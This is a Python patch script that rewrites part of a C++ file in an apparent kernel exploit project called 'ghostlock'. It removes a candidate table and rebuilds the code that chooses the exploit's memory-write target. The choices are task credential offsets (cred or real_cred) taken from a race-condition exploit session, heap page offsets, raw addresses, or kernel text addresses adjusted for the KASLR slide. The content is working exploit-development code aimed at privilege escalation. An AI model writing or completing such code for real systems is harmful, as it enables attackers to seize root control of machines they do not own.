p = r"ghostlock-app\src\core\route\select_stack_route.cpp"
lines = open(p, encoding='utf-8', newline='').read().split('\n')

# 1) drop the dead candidate table
start = next(i for i, l in enumerate(lines) if 'constexpr fn_range kCandidates[] = {' in l)
end = start
while not lines[end].rstrip().endswith('};'):
    end += 1
del lines[start:end + 1]

# 2) rebuild the child_target chain cleanly
start = next(i for i, l in enumerate(lines) if l.strip() == 'const uint64_t child_target =')
end = start
while not lines[end].rstrip().endswith(';'):
    end += 1
block = [
    '            const uint64_t child_target =',
    '                    std::getenv("GLK_TARGET_TASK_CRED") != nullptr',
    '                        ? static_cast<uint64_t>(',
    '                                  session::g_exploit_session.race.owner_task.load()) +',
    '                                  (std::getenv("GLK_TARGET_TASK_CRED")[0] == \'r\'',
    '                                           ? ::ghostlock::kernel::TASK_REAL_CRED_OFF',
    '                                           : ::ghostlock::kernel::TASK_CRED_OFF)',
    '                    : std::getenv("GLK_TARGET_PAGE_OFF") != nullptr',
    '                        ? static_cast<uint64_t>(',
    '                                  session::g_exploit_session.heap.current.base) +',
    '                                  env_off("GLK_TARGET_PAGE_OFF", 0xE60ULL)',
    '                    : std::getenv("GLK_TARGET_RAW") != nullptr',
    '                        ? env_off("GLK_TARGET_RAW", 0xdead000000002000ULL)',
    '                    : std::getenv("GLK_TARGET_IMAGE") != nullptr',
    '                        ? static_cast<uint64_t>(',
    '                                  ::ghostlock::target::address::kImageTextBase) +',
    '                                  static_cast<uint64_t>(slide_for_target) +',
    '                                  env_off("GLK_SLIDE_ADJ", 0ULL) +',
    '                                  env_off("GLK_TARGET_OFF", 0x03b97708ULL)',
    '                    : clean_alias(env_off("GLK_TARGET_OFF", 0x03b97708ULL));',
]
lines[start:end + 1] = block
open(p, 'w', encoding='utf-8', newline='').write('\n'.join(lines))
print('chain and table repaired')
